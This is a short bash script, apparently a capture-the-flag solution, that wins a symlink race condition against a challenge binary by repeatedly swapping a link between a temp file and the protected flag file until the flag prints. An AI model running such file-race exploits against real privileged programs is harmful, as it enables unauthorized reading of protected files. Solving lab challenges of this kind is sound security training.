#!/bin/bash

touch temp
touch out.txt

while ! grep -iq "SSof{.*}" out.txt; do
	ln -sf temp link
	echo "/tmp/luna/link" | /challenge/challenge >> out.txt 2>&1 &
	ln -sf /challenge/flag link
done

echo "FLAG:"
grep -io "SSof{.*}" out.txt
